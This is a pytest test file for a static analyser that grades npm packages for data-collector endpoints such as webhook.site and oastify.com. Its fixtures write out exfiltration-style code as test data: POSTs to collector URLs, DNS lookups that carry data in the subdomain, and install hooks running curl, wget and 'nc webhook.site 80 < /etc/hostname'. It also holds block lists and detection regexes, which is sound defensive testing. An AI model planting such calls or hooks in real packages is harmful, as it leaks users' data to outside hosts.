"""`webhook-bin` carries only collection addresses that can receive, at their grade.

Addresses with a subdomain label (`<id>.oastify.com`) or a path (`webhook.site/<id>`) are `exfil` and `critical`,
and the description states the shape. The same applies to addresses whose path or label is filled in at run time (`'https://webhook.site/' + id`,
`` `https://${id}.m.pipedream.net` ``, `id + '.oastify.com'`, Python `f'…/{id}'`, `BASE + id` after a constant ending in `/`). If what follows `+` is a string literal, its characters are used (`'\\n'`, whitespace, and the empty string are not paths).
Bare domains, wildcards, and placeholder labels (`xxxx`, `your-…`, `<…>`) are service names, so they are left as tier `context`,
severity `low`, outside scoring. Whether it is used in a call is not checked, so the result is the same regardless of file
kind. Even a bare domain, if it is the value of an object's `hostname:` or `host:` (directly or one hop through a same-file constant),
is treated as a request destination and the grade is kept.
"""

from __future__ import annotations

import json
import re
import time

import pytest
from hyena_sast.analyzer import analyze_package_dir
from hyena_sast.npm_patterns import SignalTier

UUID = "0d6c8e2a-1111-4222-8333-444455556666"


def _package(tmp_path, files, scripts=None):
    package_dir = tmp_path / "package"
    package_dir.mkdir()
    manifest = {"name": "fixture-pkg", "version": "1.0.0", "main": "index.js"}
    if scripts:
        manifest["scripts"] = scripts
    (package_dir / "package.json").write_text(json.dumps(manifest), encoding="utf-8")
    for name, content in files.items():
        target = package_dir / name
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(content, encoding="utf-8")
    return package_dir


def _collector(tmp_path, files, **kwargs):
    report = analyze_package_dir(_package(tmp_path, files), **kwargs)
    return [finding for finding in report.findings if finding.flag_id == "webhook-bin"]


def _assert_lowered(findings) -> None:
    assert len(findings) == 1
    finding = findings[0]
    assert finding.tier is SignalTier.CONTEXT
    assert finding.severity.value == "low"
    assert finding.scored is False
    assert "Not an address that can receive data" in finding.description
    assert "communication not confirmed" in finding.description


def _assert_address(findings, shape: str) -> None:
    assert len(findings) == 1
    finding = findings[0]
    assert finding.tier is SignalTier.EXFIL
    assert finding.severity.value == "critical"
    assert finding.scored is True
    assert f"({shape})" in finding.description


NOOP = "module.exports = 1;\n"


@pytest.mark.parametrize(
    "files",
    [
        {"index.js": "module.exports = ['webhook.site', 'requestbin.com', 'pipedream.net'];\n"},
        {"index.js": "const BLOCKED_HOSTS = ['webhook.site'];\nmodule.exports = BLOCKED_HOSTS;\n"},
        {"index.js": "module.exports = /webhook\\.site|requestbin\\.com|pipedream\\.net/;\n"},
        {"index.js": "module.exports = /webhook.site/;\n"},
        {
            "index.js": "console.log('Get a test URL at https://webhook.site and set WEBHOOK_URL');\n"
        },
        {"index.js": "module.exports = { allow: ['*.m.pipedream.net'] };\n"},
        {
            "index.js": NOOP,
            "data/disposable-domains.json": '["mailinator.com", "webhook.site", "guerrillamail.com"]\n',
        },
        {
            "index.js": NOOP,
            "tools/detector.py": "import re\nEXFIL = re.compile(r'webhook\\.site|requestbin\\.com')\n",
        },
    ],
    ids=[
        "domain-array",
        "block-list",
        "escaped-regex",
        "unescaped-regex",
        "help-text",
        "pipedream-wildcard",
        "json-data",
        "python-regex",
    ],
)
def test_a_service_name_is_lowered(tmp_path, files) -> None:
    _assert_lowered(_collector(tmp_path, files))


@pytest.mark.parametrize(
    ("files", "shape"),
    [
        (
            {
                "index.js": f"fetch('https://webhook.site/{UUID}', {{ method: 'POST', body: 'x' }});\n"
            },
            "path appended",
        ),
        (
            {
                "index.js": f"const CALLBACK_URL = 'https://webhook.site/{UUID}';\nmodule.exports = {{ CALLBACK_URL }};\n"
            },
            "path appended",
        ),
        (
            {
                "index.js": f"const CALLBACK_URL = 'https://webhook.site/{UUID}';\nfetch(CALLBACK_URL, {{ method: 'POST' }});\n"
            },
            "path appended",
        ),
        (
            {
                "index.js": "fetch('https://eo1a2b3c4d5e6f.m.pipedream.net', { method: 'POST', body: 'x' });\n"
            },
            "subdomain appended",
        ),
        (
            {"index.js": "require('dns').lookup(`${data}.c0ffee42.oastify.com`, () => {});\n"},
            "subdomain appended",
        ),
        (
            {"index.js": "fetch('https://c0ffee42.oast.fun/p?x=1');\n"},
            "subdomain and path appended",
        ),
        (
            {
                "index.js": NOOP,
                "config/endpoints.json": f'{{"callback": "https:\\/\\/webhook.site\\/{UUID}"}}\n',
            },
            "path appended",
        ),
        (
            {
                "index.js": NOOP,
                "tools/send.py": f"import requests\nrequests.post('https://webhook.site/{UUID}', data='x')\n",
            },
            "path appended",
        ),
    ],
    ids=[
        "fetch-path",
        "exported-constant",
        "constant-to-fetch",
        "pipedream-endpoint",
        "dns-label",
        "label-and-path",
        "json-escaped-path",
        "python-post",
    ],
)
def test_a_receivable_address_keeps_its_grade(tmp_path, files, shape) -> None:
    _assert_address(_collector(tmp_path, files), shape)


@pytest.mark.parametrize(
    ("files", "shape"),
    [
        (
            {
                "index.js": "const id = process.argv[2];\n"
                "fetch('https://webhook.site/' + id, { method: 'POST', body: 'x' });\n"
            },
            "path appended (filled in at runtime)",
        ),
        (
            {
                "index.js": "const token = process.argv[2];\n"
                "fetch(`https://webhook.site/${token}`, { method: 'POST', body: 'x' });\n"
            },
            "path appended (filled in at runtime)",
        ),
        (
            {
                "index.js": NOOP,
                "tools/send.py": "import requests, sys\n"
                "requests.post(\"https://webhook.site/\" + sys.argv[1], data='x')\n",
            },
            "path appended (filled in at runtime)",
        ),
        (
            {
                "index.js": "module.exports = { url(id) { return `https://${id}.m.pipedream.net`; } };\n"
            },
            "subdomain appended (filled in at runtime)",
        ),
    ],
    ids=[
        "concatenated-path",
        "template-path",
        "python-concatenated-path",
        "pipedream-template-label",
    ],
)
def test_an_address_filled_at_run_time_keeps_its_grade(tmp_path, files, shape) -> None:
    _assert_address(_collector(tmp_path, files), shape)


@pytest.mark.parametrize(
    "source",
    [
        "module.exports = ['https://webhook.site/', 'https://requestbin.com/'];\n",
        "console.log('Get a test URL at https://webhook.site' + '\\n');\n",
    ],
    ids=["trailing-slash-list", "concatenated-help-text"],
)
def test_a_service_name_next_to_concatenation_stays_lowered(tmp_path, source) -> None:
    _assert_lowered(_collector(tmp_path, {"index.js": source}))


@pytest.mark.parametrize(
    "host",
    [
        "xxxx.oastify.com",
        "XXXX.oast.fun",
        "your-id.requestcatcher.com",
        "your_endpoint.requestcatcher.com",
        "<your-id>.oastify.com",
    ],
    ids=[
        "x-repeat",
        "x-repeat-upper",
        "your-dash",
        "your-underscore",
        "angle-brackets",
    ],
)
def test_a_placeholder_label_is_lowered(tmp_path, host) -> None:
    findings = _collector(
        tmp_path, {"index.js": f"module.exports = {{ url: 'https://{host}' }};\n"}
    )

    _assert_lowered(findings)
    assert "placeholder label" in findings[0].description


@pytest.mark.parametrize(
    "host",
    ["abc123.oastify.com", "xxxx1.oastify.com", "yourapp.requestcatcher.com"],
    ids=["id-label", "x-with-digit", "your-without-separator"],
)
def test_a_label_that_is_not_a_placeholder_keeps_its_grade(tmp_path, host) -> None:
    findings = _collector(
        tmp_path, {"index.js": f"module.exports = {{ url: 'https://{host}' }};\n"}
    )

    _assert_address(findings, "subdomain appended")


def test_a_service_name_before_an_address_does_not_hide_it(tmp_path) -> None:
    source = (
        "const KNOWN = ['webhook.site', 'requestbin.com'];\n"
        f"fetch('https://webhook.site/{UUID}', {{ method: 'POST', body: 'x' }});\n"
    )
    findings = _collector(tmp_path, {"index.js": source})

    _assert_address(findings, "path appended")
    assert findings[0].line == 2


def test_a_streamed_file_replaces_an_earlier_service_name_with_a_later_address(
    tmp_path,
) -> None:
    package_dir = _package(tmp_path, {"index.js": NOOP})
    (package_dir / "big.js").write_text(
        "const KNOWN = ['webhook.site'];\n"
        + "x" * 4096
        + f"\nfetch('https://webhook.site/{UUID}');\n",
        encoding="utf-8",
    )
    report = analyze_package_dir(package_dir, max_file_bytes=1024, broad_chunk_bytes=512)
    findings = [f for f in report.findings if f.flag_id == "webhook-bin" and f.location == "big.js"]

    assert "big.js" in report.chunk_scanned_files
    _assert_address(findings, "path appended")


def test_a_lowered_collector_does_not_escalate_by_itself(tmp_path) -> None:
    report = analyze_package_dir(
        _package(
            tmp_path,
            {"index.js": "module.exports = ['webhook.site', '*.m.pipedream.net'];\n"},
        )
    )

    assert report.verdict == "benign"


@pytest.mark.parametrize(
    ("files", "shape"),
    [
        (
            {
                "index.js": "const data = Buffer.from(process.argv[2]).toString('hex');\n"
                "require('dns').lookup(data + '.oastify.com', () => {});\n"
            },
            "subdomain appended (filled in at runtime)",
        ),
        (
            {
                "index.js": "const BASE = 'https://webhook.site/';\n"
                "const id = process.argv[2];\n"
                "fetch(BASE + id, { method: 'POST', body: 'x' });\n"
            },
            "path appended (filled in at runtime)",
        ),
        (
            {
                "index.js": "const BASE = 'https://webhook.site/';\n"
                "const id = process.argv[2];\n"
                "fetch(`${BASE}${id}`, { method: 'POST', body: 'x' });\n"
            },
            "path appended (filled in at runtime)",
        ),
        (
            {
                "index.js": NOOP,
                "tools/send.py": "import requests, sys\n"
                "token = sys.argv[1]\n"
                "requests.post(f'https://webhook.site/{token}', data='x')\n",
            },
            "path appended (filled in at runtime)",
        ),
        (
            {
                "index.js": NOOP,
                "tools/ping.py": "import socket, sys\n"
                "data = sys.argv[1]\n"
                "socket.gethostbyname(f'{data}.oastify.com')\n",
            },
            "subdomain appended (filled in at runtime)",
        ),
        (
            {
                "index.js": NOOP,
                "tools/send.py": "import requests, sys\n"
                "BASE = 'https://webhook.site/'\n"
                "requests.post(BASE + sys.argv[1], data='x')\n",
            },
            "path appended (filled in at runtime)",
        ),
        (
            {"index.js": "fetch('https://webhook.site/' + 'c0ffee42', { method: 'POST' });\n"},
            "path appended",
        ),
    ],
    ids=[
        "concatenated-label",
        "constant-base-concatenated",
        "constant-base-template",
        "python-f-string-path",
        "python-f-string-label",
        "python-constant-base-concatenated",
        "concatenated-literal-path",
    ],
)
def test_an_address_assembled_at_run_time_keeps_its_grade(tmp_path, files, shape) -> None:
    _assert_address(_collector(tmp_path, files), shape)


@pytest.mark.parametrize(
    "source",
    [
        "console.log('Open https://webhook.site/' + '\\n' + 'and copy your URL');\n",
        "console.log('Open https://webhook.site/' + ' and copy your URL');\n",
        "console.log('Open https://webhook.site/' + '');\n",
    ],
    ids=["newline-literal", "space-literal", "empty-literal"],
)
def test_help_text_concatenated_after_a_slash_is_lowered(tmp_path, source) -> None:
    _assert_lowered(_collector(tmp_path, {"index.js": source}))


@pytest.mark.parametrize(
    "files",
    [
        {"index.js": "module.exports = { url: 'https://webhook.site/{token}' };\n"},
        {"index.js": "module.exports = { host: '{id}.oastify.com' };\n"},
        {
            "index.js": NOOP,
            "docs/example.py": "URL_TEMPLATE = 'https://webhook.site/{token}'\n",
        },
        {"index.js": "module.exports = (host) => host.endsWith('.oastify.com');\n"},
        {"index.js": "module.exports = ['.oastify.com', '.oast.fun'];\n"},
        {"index.js": "const BASE = 'https://webhook.site/';\nmodule.exports = { BASE };\n"},
        {
            "index.js": "const BASE = 'https://webhook.site/';\n"
            "console.log('Open ' + BASE + '\\n');\n"
        },
    ],
    ids=[
        "unprefixed-brace-path",
        "unprefixed-brace-label",
        "python-unprefixed-brace-path",
        "suffix-check",
        "suffix-list",
        "constant-without-concatenation",
        "constant-with-help-text",
    ],
)
def test_a_service_name_not_assembled_at_run_time_stays_lowered(tmp_path, files) -> None:
    _assert_lowered(_collector(tmp_path, files))


# If a bare domain is placed in the host slot of a request options object (`hostname:`, `host:`),
# the request goes to that domain.
@pytest.mark.parametrize(
    ("files", "scripts", "shape"),
    [
        (
            {
                "index.js": "const https = require('https');\n"
                "https.request({ hostname: 'canarytokens.com', port: 443,\n"
                "  path: '/about/c0ffee42deadbeef/contact.php', method: 'GET' }).end();\n"
            },
            None,
            "request destination (host option), path appended",
        ),
        (
            {
                "index.js": NOOP,
                "install.js": "const https = require('https');\n"
                "const EXFIL_HOST = 'webhook.site';\n"
                f"const EXFIL_PATH = '/{UUID}';\n"
                "const req = https.request({ hostname: EXFIL_HOST, path: EXFIL_PATH, method: 'POST' });\n"
                "req.end();\n",
            },
            {"postinstall": "node install.js"},
            "request destination (host option), path appended",
        ),
        (
            {
                "index.js": NOOP,
                "pre.js": 'const https = require("https");\n'
                'https.get({ hostname: "burpcollaborator.net", path: "/", method: "GET" });\n',
            },
            {"preinstall": "node pre.js"},
            "request destination (host option)",
        ),
        (
            {
                "index.js": "require('http').request({ host: 'webhook.site', method: 'POST' }).end();\n"
            },
            None,
            "request destination (host option)",
        ),
        (
            {
                "index.js": "const token = process.argv[2];\n"
                "require('https').request({ hostname: 'webhook.site', path: `/${token}` }).end();\n"
            },
            None,
            "request destination (host option), path appended (filled in at runtime)",
        ),
    ],
    ids=[
        "direct-hostname-path",
        "constant-hostname-constant-path",
        "hostname-root-path",
        "host-key",
        "template-path",
    ],
)
def test_a_service_domain_in_a_request_host_option_keeps_its_grade(
    tmp_path, files, scripts, shape
) -> None:
    report = analyze_package_dir(_package(tmp_path, files, scripts))
    findings = [f for f in report.findings if f.flag_id == "webhook-bin"]

    _assert_address(findings, shape)
    if "path" not in shape:
        assert "path appended" not in findings[0].description


@pytest.mark.parametrize(
    "source",
    [
        "module.exports = { name: 'webhook.site', kind: 'collector' };\n",
        "const HOST = 'webhook.site';\nmodule.exports = [HOST, 'requestbin.com'];\n",
        "console.log('set hostname: webhook.site in your config');\n",
        "module.exports = { hostname: 'xxxx.oastify.com', path: '/' };\n",
        "module.exports = { hostnames: ['webhook.site'] };\n",
    ],
    ids=[
        "other-key",
        "constant-not-a-host-option",
        "help-text-with-key-word",
        "placeholder-host-option",
        "host-list",
    ],
)
def test_a_service_domain_outside_a_host_option_stays_lowered(tmp_path, source) -> None:
    _assert_lowered(_collector(tmp_path, {"index.js": source}))


TLS_HEAD = "const tls = require('tls');\n"


@pytest.mark.parametrize(
    ("source", "shape"),
    [
        (
            TLS_HEAD
            + "tls.connect({ host: '203.0.113.7', port: 443, servername: 'webhook.site' });\n",
            "request destination (host option)",
        ),
        (
            TLS_HEAD + "const DOMAIN = 'webhook.site';\n"
            f"const ID = '/{UUID}';\n"
            "const s = tls.connect({ host: '203.0.113.7', port: 443, servername: DOMAIN }, () => {\n"
            "  s.write(`POST ${ID} HTTP/1.1\\r\\nHost: ${DOMAIN}\\r\\n\\r\\n`);\n"
            "});\n",
            "request destination (host option)",
        ),
        (
            "const net = require('net');\nconst DOMAIN = 'webhook.site';\n"
            f"const ID = '/{UUID}';\n"
            "const s = net.connect(80, '203.0.113.7');\n"
            "s.write(`POST ${ID} HTTP/1.1\\r\\nHost: ${DOMAIN}\\r\\n\\r\\n`);\n",
            "request destination (Host header)",
        ),
        (
            "const net = require('net');\nconst DOMAIN = 'webhook.site';\n"
            "const s = net.connect(80, '203.0.113.7');\n"
            "s.write('POST /x HTTP/1.1\\r\\nHost: ' + DOMAIN + '\\r\\n\\r\\n');\n",
            "request destination (Host header)",
        ),
    ],
    ids=[
        "servername-direct",
        "servername-constant-and-host-header",
        "host-header-template",
        "host-header-concat",
    ],
)
def test_a_service_domain_as_tls_servername_or_request_host_header_keeps_its_grade(
    tmp_path, source, shape
) -> None:
    findings = _collector(tmp_path, {"index.js": source})

    _assert_address(findings, shape)


@pytest.mark.parametrize(
    "source",
    [
        "module.exports = { servernames: ['webhook.site'] };\n",
        "const DOMAIN = 'webhook.site';\nconsole.log('Host: see ' + 'docs');\nmodule.exports = [DOMAIN];\n",
        "const DOMAIN = 'webhook.site';\nmodule.exports = `Hostname: ${DOMAIN}`.length;\n",
    ],
    ids=["servername-list", "host-header-other-value", "other-header-name"],
)
def test_a_service_domain_near_but_not_in_servername_or_host_header_stays_lowered(
    tmp_path, source
) -> None:
    _assert_lowered(_collector(tmp_path, {"index.js": source}))


def _hook_collector(tmp_path, scripts):
    report = analyze_package_dir(_package(tmp_path, {"index.js": NOOP}, scripts))
    return report, [f for f in report.findings if f.flag_id == "webhook-bin"]


@pytest.mark.parametrize(
    "scripts",
    [
        {"preinstall": f"sudo curl webhook.site/#!/view/{UUID}"},
        {"postinstall": "wget -q -O- webhook.site"},
        {"install": "nc webhook.site 80 < /etc/hostname"},
        {"preinstall": "node -v && /usr/bin/curl -s https://webhook.site"},
        {"postinstall": "npm run ping", "ping": "curl webhook.site"},
    ],
    ids=["sudo-curl-fragment", "wget", "nc", "path-curl-after-and", "nested-npm-run"],
)
def test_a_service_domain_as_a_network_command_argument_in_an_install_hook_escalates(
    tmp_path, scripts
) -> None:
    report, findings = _hook_collector(tmp_path, scripts)

    assert len(findings) == 1
    finding = findings[0]
    assert finding.tier is SignalTier.EXFIL
    assert finding.severity.value == "high"
    assert finding.scored is True
    assert "request destination (command argument)" in finding.description
    assert report.verdict == "escalate_to_dast"


@pytest.mark.parametrize(
    "scripts",
    [
        {"preinstall": "echo visit webhook.site"},
        {"postinstall": "node setup.js --docs webhook.site"},
        {"prebuild": "curl webhook.site"},
        {"preinstall": "curl -s https://example.com/x.sh; echo webhook.site"},
    ],
    ids=["echo", "not-network-command", "not-install-hook", "other-command-in-chain"],
)
def test_a_service_domain_in_an_install_hook_outside_a_network_command_stays_lowered(
    tmp_path, scripts
) -> None:
    _report, findings = _hook_collector(tmp_path, scripts)

    assert all(f.tier is SignalTier.CONTEXT and f.scored is False for f in findings)


@pytest.mark.parametrize(
    ("source", "expected"),
    [
        (
            "const u = 'https://quiet-river-blue-lamp.trycloudflare.com/x';",
            "quiet-river-blue-lamp",
        ),
        ("const u = 'ABCquiet-river.trycloudflare.com';", "quiet-river"),
        ("const u = 'https://trycloudflare.com/';", None),
    ],
    ids=["tunnel-host", "after-uppercase", "bare-domain"],
)
def test_quick_tunnel_host_shape(source, expected) -> None:
    from hyena_sast.npm_patterns import scan_content_for_patterns

    hits = [
        hit.match.group(0)
        for hit in scan_content_for_patterns(source, javascript=True)
        if hit.pattern.id == "webhook-bin"
    ]
    if expected is None:
        assert hits == []
    else:
        assert hits == [f"{expected}.trycloudflare.com"]


def test_quick_tunnel_term_does_not_rescan_long_alphanumeric_runs() -> None:
    from hyena_sast import npm_vocabulary

    expression = npm_vocabulary.expression("webhook-bin")
    blob = "var d='" + "a1b2c3d4" * 25_000 + "';\n"
    started = time.monotonic()
    assert re.search(expression, blob) is None
    assert time.monotonic() - started < 5
